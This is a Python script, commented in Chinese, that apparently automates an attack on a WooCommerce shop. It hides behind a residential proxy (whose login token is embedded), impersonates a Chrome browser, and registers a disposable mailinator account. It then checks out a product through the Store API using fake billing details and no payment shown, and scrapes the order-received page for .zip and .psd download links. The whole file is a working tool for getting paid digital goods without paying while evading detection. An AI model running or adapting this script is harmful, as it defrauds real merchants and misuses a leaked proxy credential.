#!/usr/bin/env python3
"""wc_grab.py —— 一次性：注册→下单→抓 order-received 页的所有下载入口"""
import json
import re
import random
import string
import sys
import time

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")
BASE = "https://mr-verify.net"


def rand(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def fetch(s, url, tries=4, **kw):
    for i in range(tries):
        try:
            return s.get(url, timeout=60, **kw)
        except Exception:
            time.sleep(6)
    return None


def main():
    s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")
    email = f"mv{rand(8)}@mailinator.com"

    r = fetch(s, f"{BASE}/my-account/")
    s.post(f"{BASE}/my-account/",
           data={"email": email, "password": "Str0ng!x" + rand(6),
                 "_wp_http_referer": "/my-account/", "register": "Register"},
           timeout=50, headers={"Referer": f"{BASE}/my-account/"})
    print("registered", email)

    r = fetch(s, f"{BASE}/wp-json/wc/store/cart")
    hdr = {"Content-Type": "application/json",
           "Nonce": r.headers.get("Nonce") or "",
           "Cart-Token": r.headers.get("Cart-Token") or "",
           "Origin": BASE, "Referer": f"{BASE}/"}
    r = s.post(f"{BASE}/wp-json/wc/store/cart/add-item",
               json={"id": 203081, "quantity": 1}, headers=hdr, timeout=45)
    hdr["Nonce"] = r.headers.get("Nonce") or hdr["Nonce"]
    hdr["Cart-Token"] = r.headers.get("Cart-Token") or hdr["Cart-Token"]

    body = {"billing_address": {"first_name": "T", "last_name": "U",
                                "address_1": "1 St", "city": "C", "state": "",
                                "postcode": "00000", "country": "US",
                                "email": email, "phone": "000"},
            "shipping_address": {"first_name": "T", "last_name": "U",
                                 "address_1": "1 St", "city": "C", "state": "",
                                 "postcode": "00000", "country": "US"}}
    r = s.post(f"{BASE}/wp-json/wc/store/checkout", json=body, headers=hdr, timeout=60)
    j = r.json()
    oid = j["order_id"]
    key = j.get("order_key", "")
    print("order", oid, "key", key)

    # 抓 order-received
    urls = [f"{BASE}/checkout/order-received/{oid}/?key={key}",
            f"{BASE}/?wc-ajax=order-received&order_id={oid}&key={key}"]
    for u in urls:
        rr = fetch(s, u)
        if not rr:
            continue
        print(f"\n{u[-55:]} -> {rr.status_code} len={len(rr.text)}")
        h = rr.text
        # 所有 download 相关
        cands = set(re.findall(r'(?:href|data-[a-z-]+)="([^"]*(?:download|\.zip|\.psd)[^"]*)"', h, re.I))
        cands |= set(re.findall(r'(https?://[^\s"\'<>]*(?:download|\.zip|\.psd)[^\s"\'<>]*)', h, re.I))
        print(f"  候选 {len(cands)}")
        for c in list(cands)[:12]:
            print("    ", c[:150].replace("&amp;", "&"))
        # 关键区块
        for kw in ["woocommerce-order-downloads", "downloads", "Download"]:
            m = re.search(kw, h)
            if m:
                print(f"  [{kw}] ...{re.sub(chr(10), ' ', h[max(0, m.start()-200):m.start()+400])[:500]}")
                break
        if cands:
            return


if __name__ == "__main__":
    main()